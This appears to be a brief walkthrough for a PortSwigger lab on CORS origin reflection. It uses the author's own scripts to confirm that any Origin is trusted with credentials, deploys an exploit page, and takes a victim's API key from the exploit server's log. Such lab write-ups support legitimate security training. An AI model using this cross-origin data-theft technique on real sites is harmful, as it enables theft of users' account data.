# CORS vulnerability with basic origin reflection

https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack

## Exploit

1. Log in (`wiener:peter`), then `python -m lib.cors.probe <lab-url> --session <session-cookie> --path /accountDetails --origin https://example.com ` — any Origin is reflected in `Access-Control-Allow-Origin` with `Access-Control-Allow-Credentials: true`.
2. `python -m lib.cors.reflect <lab-url> <exploit-url> --path /accountDetails`
3. Click "Access log" on the exploit server, copy the victim's `apikey`, and submit it as the solution.
